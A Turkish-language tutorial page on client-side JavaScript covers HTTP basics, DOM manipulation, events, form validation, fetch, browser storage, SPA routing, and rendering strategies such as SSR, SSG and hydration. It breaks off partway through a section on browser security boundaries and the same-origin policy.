---
title: Client-Side JavaScript
description: Kullanıcının cihazında çalışan JavaScript; istemci–sunucu modeli, görevleri, render stratejileri (CSR, SSR, SSG, ISR, hydration, islands), güvenlik sınırları ve performans.
---

# Client-Side JavaScript

**Client-side JavaScript** (istemci tarafı JavaScript), kullanıcının kendi cihazında, çoğunlukla da tarayıcının içinde çalışan JavaScript kodudur. Kod bir sunucudan indirilir, ama onu kullanıcının bilgisayarı ya da telefonu çalıştırır. Bir web sayfasında düğmeye tıklayınca açılan menü, formu yanlış doldurduğunuzda beliren uyarı ve sayfa yenilenmeden gelen yeni mesajlar client-side JavaScript'in işidir.

::: info Bu konuda
- İstemci–sunucu modeli; HTTP isteği ve yanıtı
- Bir sayfa açılırken tarayıcıda olan adımlar
- Client-side JavaScript'in görevleri: sayfayı değiştirmek, olaylara tepki vermek, form doğrulama, `fetch`, depolama, yönlendirme, animasyon
- Render stratejileri: CSR, SSR, SSG, ISR, hydration ve islands mimarisi
- Güvenlik sınırları: açık kod, istemci doğrulaması, aynı köken politikası, CORS, CSP, kum havuzu, XSS
- Performans: JavaScript'in maliyeti, `defer` / `async` / `type="module"`, kod bölme, Core Web Vitals
- Aşamalı geliştirme (**progressive enhancement**) ve `<noscript>`
:::

## İstemci–sunucu modeli

"Client-side" (istemci tarafı) adını anlamak için önce web'in nasıl çalıştığına bakalım. Web, **istemci–sunucu modeli** (**client–server model**) üzerine kuruludur. Bu modelde iki taraf vardır:

- **İstemci** (**client**): Bir şey isteyen taraftır. Web'de bu genellikle kullanıcının tarayıcısıdır. Bir mobil uygulama ya da komut satırından istek gönderen `curl` gibi bir araç da istemci olabilir.
- **Sunucu** (**server**): İsteği karşılayıp cevap üreten taraftır. Genellikle uzak bir veri merkezinde ya da bulutta, sürekli açık duran bir bilgisayardır.

Bunu bir restoran gibi düşünebilirsiniz. Masadaki müşteri istemcidir: sipariş verir, gelen tabağı görür ve yer. Mutfak sunucudur: siparişi alır, yemeği hazırlar ve gönderir. Client-side JavaScript masada, yani kullanıcının önünde çalışan koddur. Mutfakta çalışan kod ise [Server-Side JavaScript](./server-side-javascript) konusunun konusudur.

İki taraf birbiriyle **HTTP** (**HyperText Transfer Protocol**) adlı ortak bir dille konuşur. HTTP'de her konuşma iki mesajdan oluşur: istemcinin gönderdiği bir **istek** (**request**) ve sunucunun geri gönderdiği bir **yanıt** (**response**).

<ClientServerDiagram />

### HTTP isteği

Bir HTTP isteği dört parçadan oluşur:

- **Yöntem** (**method**): Ne yapmak istediğinizi söyler. `GET` bir şeyi okumak, `POST` yeni bir şey göndermek, `PUT` ve `PATCH` var olan bir şeyi güncellemek, `DELETE` silmek içindir.
- **Adres** (**URL**): Neyi istediğinizi söyler.
- **Başlıklar** (**headers**): İstekle ilgili ek bilgilerdir: hangi biçimde cevap beklediğiniz, hangi dili tercih ettiğiniz gibi.
- **Gövde** (**body**): İsteğe bağlıdır. `POST` ile bir form gönderirken formdaki veriler gövdede taşınır.

Bir mağaza sitesinden kitap kategorisindeki ürünleri isteyen bir istek şöyle görünür:

```http
GET /api/urunler?kategori=kitap HTTP/1.1
Host: magaza.example
Accept: application/json
Accept-Language: tr-TR
```

İlk satır "HTTP/1.1 kurallarıyla, `/api/urunler` adresindeki kitap kategorisini okumak (`GET`) istiyorum" der. `Host` hangi siteye gidildiğini, `Accept` cevabın JSON biçiminde istendiğini, `Accept-Language` de Türkçe tercih edildiğini söyler. Bu istekte gövde yoktur, çünkü bir şey göndermiyor, yalnızca okuyoruz.

### HTTP yanıtı

Yanıt da üç parçadan oluşur: bir **durum kodu** (**status code**), başlıklar ve gövde.

```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Cache-Control: max-age=60

[{ "id": 1, "ad": "JavaScript Kitabı", "fiyat": 420 }]
```

`200 OK` "istek başarılı" demektir. `Content-Type`, gövdenin JSON biçiminde olduğunu söyler. `Cache-Control: max-age=60` ise tarayıcıya "bu cevabı 60 saniye boyunca saklayıp yeniden kullanabilirsin" der. Boş satırdan sonra gelen gövde, istenen veridir.

**JSON** (**JavaScript Object Notation**), verileri metin olarak yazmanın yaygın bir biçimidir. Köşeli parantezler bir listeyi, süslü parantezler bir kaydı gösterir; her kayıt `"ad": değer` çiftlerinden oluşur. Yukarıdaki gövde, tek bir ürün içeren bir listedir.

Durum kodları üç basamaklı sayılardır ve ilk basamakları anlamlarını gösterir:

| Durum kodu grubu | Anlamı | Örnekler |
| --- | --- | --- |
| 1xx | Bilgi | `101 Switching Protocols` (WebSocket bağlantısına geçiş) |
| 2xx | Başarılı | `200 OK`, `201 Created` (oluşturuldu), `204 No Content` (içerik yok) |
| 3xx | Yönlendirme | `301 Moved Permanently` (kalıcı olarak taşındı), `304 Not Modified` (değişmedi, elindekini kullan) |
| 4xx | İstemci hatası | `400 Bad Request` (hatalı istek), `401 Unauthorized` (kimlik doğrulanmadı), `403 Forbidden` (yasak), `404 Not Found` (bulunamadı) |
| 5xx | Sunucu hatası | `500 Internal Server Error` (sunucuda hata), `503 Service Unavailable` (hizmet şu an verilemiyor) |

::: tip Akılda tutun
"Client-side" ve "server-side" ayrımı, kodun **nerede çalıştığını** anlatır. Dil iki tarafta da aynı JavaScript'tir. Değişen, kodun erişebildiği araçlar ve üstlendiği sorumluluklardır.
:::

## Bir sayfa açılırken neler olur?

Adres çubuğuna bir adres yazıp Enter'a bastığınızda tarayıcı kabaca şu adımları izler:

1. **Adresi bulma** (**DNS lookup**): İnternetteki bilgisayarlar birbirini adla değil, IP adresi denen sayılarla bulur. Tarayıcı önce `magaza.example` adının hangi IP adresine karşılık geldiğini öğrenir. Bu, telefon rehberinde bir kişinin numarasını aramaya benzer.
2. **Bağlantı kurma**: Tarayıcı sunucuyla bir bağlantı açar (TCP; HTTP/3'te QUIC). Adres `https` ile başlıyorsa iki taraf ayrıca şifreli bir kanal kurmak için anlaşır (**TLS handshake**, TLS el sıkışması).
3. **HTML'i isteme**: Tarayıcı sayfanın HTML belgesini ister, sunucu gönderir.
4. **Ayrıştırma** (**parsing**): Tarayıcı HTML metnini baştan sona okur ve ondan sayfanın bir modelini kurar. Bu modelin adı **DOM**'dur (**Document Object Model**, Belge Nesne Modeli): sayfadaki her öğeyi bir nesne olarak içeren bir ağaçtır. CSS dosyalarından da benzer bir model, **CSSOM** (**CSS Object Model**) kurulur.
5. **Betikleri çalıştırma**: Okurken bir `<script>` öğesine rastlarsa, öğenin özniteliklerine göre JavaScript dosyasını indirir ve çalıştırır. Bir `<script>` öğesinin içindeki ya da gösterdiği JavaScript koduna **betik** (**script**) denir.
6. **Ekrana çizme** (**render**): DOM ile CSSOM birleştirilir. Her öğenin ekranda nereye geleceği ve ne kadar yer kaplayacağı hesaplanır (**layout**, yerleşim). Sonra öğeler piksellere boyanır (**paint**) ve katmanlar üst üste konup ekrana verilir (**composite**).
7. **Etkileşim**: Sayfa görünür ve kullanılabilir hale gelir. Bundan sonra client-side JavaScript kullanıcının hareketlerini dinler, gerekirse sunucudan yeni veri ister ve sayfayı günceller.

Bu adımların ayrıntıları [JavaScript ve HTML ilişkisi](./javascript-and-html), [JavaScript ve CSS ilişkisi](./javascript-and-css) ve [Browser Runtime](./browser-runtime) konularında işlenir.

## Client-side JavaScript ne işler yapar?

Bu bölümdeki kod örneklerini okumak için JavaScript bilmeniz gerekmiyor. Her örnekten önce ne yapacağını, sonra da satırların ne anlama geldiğini anlatacağız. `//` işaretinden sonra gelen yazılar **yorumdur**: JavaScript onları çalıştırmaz, biz açıklama için yazıyoruz. `const ad = ...` biçimindeki satırlar bir değeri bir ada bağlar; sonraki satırlar o değere bu adla seslenir.

### 1. Sayfayı değiştirmek

JavaScript, DOM ağacındaki öğeleri bulabilir, değiştirebilir, yenilerini ekleyebilir ve silebilir. Ağaç değişince tarayıcı ekranı da günceller. Aşağıdaki kod sayfanın başlığını değiştirir ve başlığın hemen altına yeni bir paragraf ekler:

```js
const baslik = document.querySelector('h1') // Sayfadaki ilk <h1> öğesini bul
baslik.textContent = 'Sepetiniz'            // Metnini "Sepetiniz" yap

const uyari = document.createElement('p')   // Yeni bir <p> öğesi oluştur (henüz sayfada değil)
uyari.className = 'uyari'                   // Ona "uyari" CSS sınıfını ver
uyari.textContent = 'Sepetinizde 3 ürün var.' // İçine metin yaz
baslik.after(uyari)                         // Başlığın hemen arkasına yerleştir
```

`document`, tarayıcının sayfayı temsil eden nesnesidir. `querySelector`, CSS'ten tanıdığınız seçicilerle öğe arar. `createElement` yeni bir öğe oluşturur ama onu sayfaya koymaz; sayfaya koyan son satırdaki `after` metodudur. Bu satırlar çalıştıktan sonra sayfada şu HTML'in karşılığı görünür: `<h1>Sepetiniz</h1><p class="uyari">Sepetinizde 3 ürün var.</p>`.

### 2. Kullanıcıya tepki vermek

Kullanıcının tıklaması, yazması, sayfayı kaydırması ya da sayfanın yüklenmesi tarayıcıda birer **olay** (**event**) olarak bildirilir: `click`, `input`, `submit`, `keydown`, `scroll`, `resize`, `load` gibi. JavaScript bir olaya bir fonksiyon bağlar; olay gerçekleşince tarayıcı o fonksiyonu çağırır. Böyle "sonra, olay olunca çağrılmak üzere" başka bir koda teslim edilen fonksiyonlara **geri çağırma fonksiyonu** (**callback**) denir.

Aşağıdaki örnekte bir "Menü" düğmesi var. Düğmeye her tıklandığında menü gizliyse görünür, görünüyorsa gizlenir:

```html
<button id="menu-dugmesi" aria-expanded="false">Menü</button>
<nav id="menu" hidden>…</nav>
```

```js
const menuDugmesi = document.querySelector('#menu-dugmesi') // Düğmeyi bul
const menu = document.querySelector('#menu')                // Menüyü bul

menuDugmesi.addEventListener('click', () => {               // Düğmeye tıklanınca bu fonksiyon çalışır:
  menu.hidden = !menu.hidden                                //   gizliyse göster, görünüyorsa gizle
  menuDugmesi.setAttribute('aria-expanded', String(!menu.hidden)) // ekran okuyuculara durumu bildir
})
```

`addEventListener('click', ...)`, "bu düğmeye tıklanınca şu fonksiyonu çağır" demektir. `() => { ... }` yazımı küçük bir fonksiyon tanımlar; bu yazıma **ok fonksiyonu** (**arrow function**) denir. Fonksiyonun içindeki `!` işareti "değil" anlamına gelir: `!menu.hidden`, menü gizliyse `false`, görünüyorsa `true` verir. Böylece her tıklamada `hidden` değeri tersine döner. Son satır, düğmenin `aria-expanded` özniteliğini güncelleyerek ekran okuyucu kullanan ziyaretçilere menünün açık olup olmadığını bildirir.

### 3. Formu anında denetlemek

HTML, form alanlarına basit kurallar koymanızı sağlar: `required` (zorunlu), `type="email"` (e-posta biçiminde olmalı), `minlength` (en az şu kadar karakter), `pattern` (şu kalıba uymalı). JavaScript, **Kısıt Doğrulama API'si** (**Constraint Validation API**) ile bu kurallara erişir ve kullanıcıya daha kişisel uyarılar gösterebilir.

Aşağıdaki kod iki iş yapar. Kullanıcı e-posta kutusuna her harf yazdığında, yazılanın e-posta biçiminde olup olmadığına bakar ve değilse kendi uyarı metnini koyar. Form gönderilmek istendiğinde de, geçersiz bir alan varsa gönderimi durdurup uyarıyı gösterir:

```js
const form = document.querySelector('#kayit')
const eposta = form.elements.eposta // Formdaki name="eposta" alanı

eposta.addEventListener('input', () => {        // Kutuya her yazıldığında:
  if (eposta.validity.typeMismatch) {           //   yazılan e-posta biçiminde değilse
    eposta.setCustomValidity('Geçerli bir e-posta adresi girin.') // kendi uyarımızı koy
  } else {
    eposta.setCustomValidity('')                //   biçim doğruysa uyarıyı kaldır (boş metin: geçerli)
  }
})

form.addEventListener('submit', (olay) => {     // Form gönderilmek istendiğinde:
  if (!form.checkValidity()) {                  //   formda geçersiz bir alan varsa
    olay.preventDefault()                       //   gönderimi durdur
    form.reportValidity()                       //   ve tarayıcının uyarı balonlarını göster
  }
})
```

`if (...) { ... } else { ... }` yapısı "koşul doğruysa ilk bloğu, değilse ikinci bloğu çalıştır" demektir. Kullanıcı kutuya "ali" yazarsa `typeMismatch` doğru olur ve alan "Geçerli bir e-posta adresi girin." uyarısıyla geçersiz sayılır. "ali@ornek.com" yazınca uyarı kaldırılır. `olay.preventDefault()`, tarayıcının formu göndermek gibi varsayılan davranışını iptal eder. Formlar [JavaScript ve HTML ilişkisi](./javascript-and-html) konusunda ayrıntılı anlatılır.

::: danger İstemci doğrulaması güvenlik sağlamaz
Kullanıcı JavaScript'i kapatabilir, geliştirici araçlarıyla (DevTools) kodu ve formu değiştirebilir ya da isteği tarayıcıyı hiç kullanmadan (`curl` ya da Postman gibi araçlarla) doğrudan sunucuya gönderebilir. İstemci doğrulaması yalnızca **kullanıcı deneyimi** (**user experience**, UX) içindir: kullanıcıya hatasını hemen gösterir. Her veri sunucuda **yeniden doğrulanmalıdır**.
:::

### 4. Sayfayı yenilemeden veri almak: AJAX ve fetch

Eskiden sunucudan yeni bir bilgi almak için bütün sayfanın yeniden yüklenmesi gerekirdi. Bugün JavaScript, sayfa yerinde dururken arka planda sunucuya istek gönderip cevabı sayfanın yalnızca ilgili kısmına yerleştirebilir. Bu tekniğe 2005'te Jesse James Garrett **AJAX** (**Asynchronous JavaScript and XML**) adını verdi. Adında XML geçse de bugün veri neredeyse her zaman JSON biçimindedir. Eski yöntem `XMLHttpRequest` (XHR) nesnesiydi; modern yöntem `fetch` fonksiyonudur.

Adındaki "asenkron" (**asynchronous**, eşzamansız) sözcüğü önemlidir. Sunucudan cevap gelmesi zaman alır; JavaScript bu sırada sayfayı dondurup beklemez. Bunun yerine `fetch` hemen bir **söz** (**Promise**) döndürür: "cevap gelince sana haber vereceğim". `await` sözcüğü bu sözün yerine gelmesini bekler; `await` kullanan fonksiyonun başına da `async` yazılır. Promise, `async` ve `await` ilerleyen bölümlerde ayrıntılı anlatılacak. Şimdilik "`await` = cevabı bekle" diye okuyabilirsiniz.

Aşağıdaki kod, bir kategorinin ürünlerini sunucudan isteyen bir fonksiyon tanımlar ve onu kullanır:

```js
async function urunleriGetir(kategori) {
  // 1. İsteği gönder ve yanıtı bekle
  const yanit = await fetch(`/api/urunler?kategori=${encodeURIComponent(kategori)}`, {
    headers: { Accept: 'application/json' }
  })

  // 2. Sunucu bir hata koduyla döndüyse (404, 500...) hata fırlat
  if (!yanit.ok) {
    throw new Error(`Sunucu hatası: ${yanit.status}`)
  }

  // 3. Gövdedeki JSON metnini JavaScript verisine çevirip döndür
  return yanit.json()
}

try {
  const urunler = await urunleriGetir('kitap')
  console.log(urunler.length, 'ürün geldi')
} catch (hata) {
  console.error('Ürünler alınamadı:', hata) // Ağ hatası ya da sunucu hatası buraya düşer
}
```

Adım adım okuyalım:

1. Ters tırnakla yazılan `` `/api/urunler?kategori=${...}` ``, içine değer yerleştirilebilen bir metindir; `${...}` kısmının yerine kategori adı gelir. `encodeURIComponent`, kategori adındaki boşluk ve `&` gibi adreste özel anlamı olan karakterleri güvenli biçime çevirir (`kitap & dergi` → `kitap%20%26%20dergi`). `fetch` isteği gönderir; `await` yanıtı bekler.
2. `yanit.ok`, durum kodu 200 ile 299 arasındaysa `true` olur. Değilse `throw` ile bir hata fırlatılır ve fonksiyon orada durur.
3. `yanit.json()`, gövdedeki JSON metnini okuyup JavaScript'in anlayacağı bir listeye çevirir.

Alttaki `try { ... } catch (hata) { ... }` yapısı "bu bloğu dene; bir hata çıkarsa `catch` bloğuna geç" demektir. Böylece ağ koptuğunda ya da sunucu hata verdiğinde sayfa çökmez, kullanıcıya anlamlı bir mesaj gösterilebilir.

Bir ayrıntı: `try` bloğundaki `await`, bir fonksiyonun dışında kullanılıyor. Bu yalnızca modül olarak yüklenen betiklerde (`<script type="module">`) mümkündür; klasik bir betikte aynı kodu bir `async` fonksiyonun içine almanız gerekir.

::: warning fetch, HTTP hatalarında reddedilmez
`fetch`'in verdiği söz yalnızca **ağ hatasında** bozulur (bağlantı yok, adres bulunamadı, tarayıcı isteği güvenlik nedeniyle engelledi). Sunucu `404` ya da `500` gibi bir hata koduyla cevap verdiğinde söz yine **başarıyla** yerine gelir; çünkü teknik olarak bir cevap gelmiştir. Bu yüzden her zaman `yanit.ok` (durum 200–299 ise `true`) ya da `yanit.status` değerini kendiniz kontrol edin.
:::

### 5. Veriyi kullanıcının cihazında saklamak

Tarayıcı, küçük ya da büyük verileri kullanıcının kendi cihazında saklamanın birkaç yolunu sunar. Örneğin kullanıcının seçtiği tema, sayfayı kapatıp açtığında da hatırlanabilir. Tablodaki **köken** (**origin**), kabaca "aynı site" demektir; tam tanımı aşağıdaki "Güvenlik sınırları" bölümünde.

| Yöntem | Kapasite (yaklaşık) | Ne kadar kalır? | Erişim | Tipik kullanım |
| --- | --- | --- | --- | --- |
| Çerez (**cookie**) | Çerez başına ~4 KB | Belirlenen süre boyunca ya da tarayıcı kapanana kadar | Her HTTP isteğiyle sunucuya da gider; `HttpOnly` ise JavaScript okuyamaz | Oturum kimliği, tercihler |
| `localStorage` | Köken başına ~5 MB | Silinene kadar | Anında (senkron), yalnızca metin | Tema, yarım kalan taslak, küçük önbellek |
| `sessionStorage` | Köken başına ~5 MB | Sekme kapanınca silinir | Anında (senkron), yalnızca metin, o sekmeye özel | Çok adımlı bir formun ara durumu |
| IndexedDB | Diskin önemli bir kısmı (tarayıcıya göre değişir) | Silinene kadar | Asenkron; yapılandırılmış veri, işlemler (**transactions**), dizinler | Çevrimdışı çalışan uygulamaların verisi, büyük veri |
| Cache API | IndexedDB ile ortak kota | Silinene kadar | Asenkron; istek–yanıt çiftleri | Service Worker ile çevrimdışı çalışma |

```js
// localStorage: yalnızca metin saklar
localStorage.setItem('tema', 'koyu')                                  // "tema" adıyla "koyu" metnini sakla
localStorage.setItem('sepet', JSON.stringify([{ id: 1, adet: 2 }]))   // Listeyi önce JSON metnine çevir
const sepet = JSON.parse(localStorage.getItem('sepet') ?? '[]')       // Okurken metni yeniden listeye çevir

// sessionStorage: aynı kullanım, ama yalnızca bu sekme açıkken
sessionStorage.setItem('adim', '2')

// Çerez: document.cookie ile yazılır ve okunur
document.cookie = 'dil=tr; Max-Age=31536000; Path=/; SameSite=Lax; Secure'

// Cache API: bir sayfayı çevrimdışı kullanım için önbelleğe al (modül içinde)
const onbellek = await caches.open('v1')
await onbellek.add('/offline.html')
```

`localStorage` ve `sessionStorage` yalnızca metin saklayabildiği için, bir liste ya da kayıt saklamak istediğinizde onu önce `JSON.stringify` ile JSON metnine çevirirsiniz. Okurken de `JSON.parse` ile geri çevirirsiniz. `??` operatörü "soldaki değer yoksa sağdakini kullan" demektir: `sepet` adıyla hiçbir şey saklanmamışsa `getItem` `null` döndürür ve yerine boş liste metni (`'[]'`) kullanılır. Çerez satırındaki `Max-Age=31536000`, çerezin bir yıl (saniye cinsinden) saklanacağını söyler.

::: warning Hassas veriyi localStorage'da tutmayın
Sayfada çalışan her betik `localStorage`'ı okuyabilir. Sayfanızda bir XSS açığı (aşağıda anlatılıyor) olursa, orada saklanan oturum anahtarı (**access token**, erişim belirteci) saldırganın eline geçer. Oturum bilgisini mümkünse `HttpOnly`, `Secure` ve `SameSite` öznitelikleri verilmiş bir çerezde tutun. `HttpOnly` çerezlere JavaScript hiç erişemez; yalnızca tarayıcı onları sunucuya gönderir.
:::

### 6. Sayfa yenilenmeden sayfa değiştirmek

Klasik bir sitede her bağlantıya tıkladığınızda tarayıcı sunucudan yepyeni bir HTML belgesi ister. **Tek sayfalı uygulamalar** (**Single-Page Application**, SPA) ise sayfalar arası geçişte yeni bir belge istemez. JavaScript adres çubuğunu **History API** ile değiştirir ve yeni ekranı kendisi çizer. Sonuç daha akıcı bir geçiştir.

Aşağıdaki örnekte `ekraniCiz`, verilen adrese ait ekranı çizen ve uygulamanın kendisinin yazdığı bir fonksiyon olsun. Kod, `data-ic` özniteliği taşıyan site içi bağlantıları yakalar:

```js
function git(yol) {
  history.pushState({}, '', yol) // Adres çubuğunu değiştir; sayfa yeniden YÜKLENMEZ
  ekraniCiz(yol)                 // Yeni adresin ekranını çiz
}

// Kullanıcı tarayıcının geri / ileri düğmesine bastığında
window.addEventListener('popstate', () => {
  ekraniCiz(location.pathname)   // Adres çubuğundaki yolun ekranını çiz
})

// Sayfanın herhangi bir yerine tıklandığında
document.addEventListener('click', (olay) => {
  const baglanti = olay.target.closest('a[data-ic]') // Tıklanan yer bir site içi bağlantı mı?
  if (!baglanti) return                              // Değilse karışma
  olay.preventDefault()                              // Tarayıcının sayfayı yeniden yüklemesini engelle
  git(baglanti.getAttribute('href'))                 // Bağlantının adresine kendimiz git
})
```

Kullanıcı `<a href="/hakkinda" data-ic>` bağlantısına tıklayınca tarayıcı normalde `/hakkinda` sayfasını sunucudan isterdi. `preventDefault` bunu engeller; `git` adres çubuğunu `/hakkinda` yapar ve ekranı JavaScript ile çizer. Geri düğmesine basılınca tarayıcı adres çubuğunu önceki adrese döndürür ve `popstate` olayını gönderir; kod da o adresin ekranını çizer.

Okuduğunuz bu site de böyle çalışır: bir bağlantıya tıkladığınızda tarayıcı yeni bir belge yüklemez, VitePress yeni sayfanın içeriğini yerine koyar.

### 7. Animasyon ve görsel geri bildirim

- **CSS geçişleri ve animasyonları**: En kolay ve çoğu zaman en verimli yol budur. JavaScript yalnızca bir sınıf ekler (`el.classList.add('gorunur')`); hareketi CSS yapar.
- **`requestAnimationFrame`**: Tarayıcı ekranı saniyede onlarca kez yeniden çizer. `requestAnimationFrame` verdiğiniz fonksiyonu bir sonraki çizimden hemen önce çalıştırır. JavaScript ile kare kare animasyon yapmanın doğru yolu budur.
- **Web Animations API**: CSS animasyonlarını JavaScript'ten başlatıp durdurmayı sağlar: `el.animate([{ opacity: 0 }, { opacity: 1 }], { duration: 200 })` satırı, öğeyi 200 milisaniyede görünmezden görünüre getirir.

Ayrıntılar: [JavaScript ve CSS ilişkisi](./javascript-and-css).

## Render stratejileri: HTML nerede üretilir?

Bu bölümde **render** sözcüğünü, sayfanın HTML'inin üretilmesi anlamında kullanacağız. Bir ürün sayfasının HTML'i, içine ürünün adı ve fiyatı yerleştirilerek üretilir. Bu işin **nerede** (sunucuda mı, tarayıcıda mı) ve **ne zaman** (her istekte mi, önceden bir kez mi) yapıldığı, client-side JavaScript'in ne kadar iş yükleneceğini, sayfanın ne kadar çabuk görüneceğini ve arama motorlarının sayfayı ne kadar kolay okuyacağını belirler.

Restoran örneğine dönelim. Bir yemeği müşteriye ulaştırmanın dört yolu var:

- **CSR**: Mutfak malzemeyi ve tarifi masaya gönderir; yemeği müşteri kendisi pişirir.
- **SSR**: Her sipariş gelince yemek mutfakta taze pişirilip hazır gönderilir.
- **SSG**: Yemekler sabahtan bir kez hazırlanıp paketlenir; sipariş gelince hazır paket hemen verilir.
- **ISR**: Hazır paketler satılır, ama belirli aralıklarla tazeleri hazırlanıp eskilerinin yerine konur.

<RenderingModesDiagram />

Şimdi aynı stratejilerin teknik tanımlarına bakalım:

- **CSR** (**Client-Side Rendering**, istemci tarafında render): Sunucu neredeyse boş bir HTML (`<div id="app"></div>` gibi tek bir kap) ve büyük bir JavaScript dosyası gönderir. Sayfanın içeriğini tarayıcıda JavaScript üretir. Kullanıcı, JavaScript indirilip çalışana kadar boş bir sayfa görür. Klasik SPA'lar böyle çalışır.
- **SSR** (**Server-Side Rendering**, sunucu tarafında render): Her istekte sunucu gerekli veriyi çeker ve sayfanın tam HTML'ini üretip gönderir. Kullanıcı içeriği hemen görür; ardından JavaScript yüklenir ve sayfayı etkileşimli hale getirir.
- **SSG** (**Static Site Generation**, statik site üretimi): Bütün sayfaların HTML'i, site yayına alınmadan önce bir kez üretilir. Bu hazırlık aşamasına **derleme** (**build**) denir. Üretilen dosyalar bir **CDN**'e (**Content Delivery Network**, içerik dağıtım ağı) konur. CDN, dosyaların kopyalarını dünyanın dört bir yanındaki sunuculara dağıtan ve her kullanıcıya en yakın kopyayı veren bir ağdır. İstek geldiğinde hazır dosya hemen gönderilir. Okuduğunuz bu site, VitePress ile SSG yöntemiyle üretilmiştir.
- **ISR** (**Incremental Static Regeneration**, artımlı statik yeniden üretim): SSG gibi hazır sayfalar sunar, ama sayfaları belirli aralıklarla ya da istek üzerine arka planda yeniden üretir. Böylece sayfalar hem hızlı hem de görece güncel kalır. Next.js ile yaygınlaşmıştır.

Aşağıdaki tabloda **SEO** (**Search Engine Optimization**, arama motoru optimizasyonu), sayfanın Google gibi arama motorlarında ne kadar kolay bulunduğunu anlatır. Arama motorları hazır HTML'i en kolay okur; içeriği JavaScript'le sonradan üretilen sayfaları okumaları daha zor ve gecikmelidir.

| Strateji | HTML nerede üretilir? | Ne zaman? | İlk içerik ne zaman görünür? | Arama motoru (SEO) | Sunucu yükü | Örnek araçlar |
| --- | --- | --- | --- | --- | --- | --- |
| CSR | Tarayıcıda | Her ziyarette | Geç (JavaScript'i bekler) | Zayıf ya da gecikmeli | Düşük | Vite + React / Vue SPA |
| SSR | Sunucuda | Her istekte | Erken | İyi | Yüksek | Next.js, Nuxt, SvelteKit, React Router |
| SSG | Derleme makinesinde | Derleme sırasında | En erken (CDN'den) | İyi | Çok düşük | VitePress, Astro, Eleventy, Hugo |
| ISR | Sunucuda, arka planda | Belirli aralıklarla ya da isteğe bağlı | Erken | İyi | Orta | Next.js |

### Hydration

SSR ve SSG'de tarayıcıya gelen HTML hemen görünür, ama henüz "cansızdır": düğmelere tıklama dinleyicileri bağlanmamıştır, sayfadaki bileşenlerin hafızası (**state**, durum) kurulmamıştır. Bu, vitrindeki bir manken gibidir: tam olarak bir insana benzer ama hareket etmez. **Hydration**, JavaScript'in sunucuda üretilmiş bu HTML'in üzerine olay dinleyicilerini ve durumu bağlayarak sayfayı canlandırmasıdır. Türkçede yerleşmiş bir karşılığı olmadığı için genellikle İngilizce adıyla kullanılır.

::: warning Hydration'ın maliyeti
Hydration sırasında framework genellikle sayfanın bileşenlerini tarayıcıda bir kez daha çalıştırır. Bu sırada sayfa görünür ama birkaç yüz milisaniye (yavaş cihazlarda saniyelerce) tıklamalara tepki vermeyebilir. Ayrıca sunucunun ürettiği HTML ile tarayıcının ürettiği sonuç birbirini tutmazsa **hydration uyumsuzluğu** (**hydration mismatch**) hataları oluşur. Saat, tarih ya da rastgele sayı gibi iki tarafta farklı çıkan değerler bu hatanın sık nedenleridir.
:::

### Islands mimarisi ve diğer yaklaşımlar

Hydration'ın maliyetini azaltmak için başka yaklaşımlar da geliştirilmiştir:

- **Islands mimarisi** (**islands architecture**, adalar mimarisi): Sayfanın büyük kısmı statik HTML olarak kalır. Yalnızca etkileşimli parçalar (arama kutusu, sepet düğmesi, yorum formu) birbirinden bağımsız "adalar" olarak canlandırılır. Statik bir denizin içinde küçük etkileşimli adalar düşünün. Gönderilen JavaScript miktarı büyük ölçüde azalır. Astro bu yaklaşımın en bilinen örneğidir.
- **Kısmi ve aşamalı hydration** (**partial / progressive hydration**): Bileşenleri ancak ekranda göründüklerinde ya da kullanıcı onlarla etkileşime geçtiğinde canlandırmak.
- **Akışlı SSR** (**streaming SSR**): Sunucu HTML'i tek parça halinde değil, hazır oldukça parça parça gönderir. Tarayıcı ilk parçaları sayfanın tamamını beklemeden çizmeye başlar.
- **Kaldığı yerden devam etme** (**resumability**): Qwik framework'ünün yaklaşımıdır. Sunucu, sayfanın durumunu HTML'in içine yazar; tarayıcı bileşenleri yeniden çalıştırmadan, kaldığı yerden devam eder.

::: tip Akılda tutun
HTML ne kadar önce ve ne kadar uzakta (sunucuda, derlemede) üretilirse, kullanıcı içeriği o kadar çabuk görür ve tarayıcıya o kadar az iş düşer. Etkileşim ise her durumda tarayıcıdaki JavaScript'le gelir.
:::

## Güvenlik sınırları

Client-side JavaScript kullanıcının denetimindeki bir makinede çalışır. Bu basit gerçek iki temel kuralı doğurur.

::: danger Kural 1: Client-side kod herkese açıktır
Tarayıcıya gönderilen her satır kod okunabilir: "Sayfa kaynağını görüntüle" komutuyla, geliştirici araçlarının **Sources** paneliyle ya da dosyayı doğrudan indirerek. Kodu **küçültmek** (**minification**, boşlukları ve uzun adları atarak dosyayı kısaltmak) ya da **karartmak** (**obfuscation**, kodu bilerek okunmaz hale getirmek) onu yalnızca zor okunur yapar, gizlemez. API gizli anahtarlarını (**secret key**), parolaları, veritabanı bağlantı bilgilerini ve güvenlik açısından kritik iş kurallarını asla istemci koduna koymayın.
:::

::: danger Kural 2: İstemciye asla güvenmeyin
Kullanıcı JavaScript'i kapatabilir, değişkenlerin değerini konsoldan değiştirebilir, sunucuya giden istekteki fiyatı ya da kullanıcı kimliğini elle düzenleyebilir. Bu yüzden "Bu kullanıcı bu işlemi yapabilir mi?", "Bu ürünün fiyatı nedir?", "Bu veri geçerli mi?" gibi kararlar her zaman **sunucuda** verilmelidir.
:::

Tarayıcı da kullanıcıyı kötü niyetli sitelere karşı korumak için kendi sınırlarını çizer. Aşağıda bu sınırları tek tek göreceğiz.

### Köken ve aynı köken politikası

Bir sekmede bankanızın sitesi, başka bir sekmede rastgele girdiğiniz bir site açık olsun. O rastgele sitedeki JavaScript, banka sekmenizdeki hesap bakiyenizi okuyabilir miydi? Tarayıcının buna izin vermemesini sağlayan kurala **aynı köken politikası** (**same-origin policy**, SOP) denir. Bu kural tarayıcı güvenliğinin temelidir: bir kökenden yüklenen betik, başka bir kökenin verisini (sunucu yanıtlarını, sayfasını, depoladığı verileri) varsayılan olarak okuyamaz.

**Köken** (**origin**), bir adresin üç parçasının birleşimidir:

- **Şema** (**scheme**): `https` ya da `http`
- **Alan adı** (**host**): `magaza.example`
- **Port** (**port**): `443` gibi bir kapı numarası. Yazılmazsa `https` için 443, `http` için 80 varsayılır.

Bu üç parçadan **biri bile** farklıysa köken farklıdır. `https://magaza.example` adresine göre:

| Adres | Aynı köken mi? | Neden |
| --- | --- | --- |
| `https://magaza.example/sepet` | Evet | Yalnızca yol (`/sepet`) farklı; yol kökene dahil değildir |
| `http://magaza.example` | Hayır | Şema farklı (`http`) |
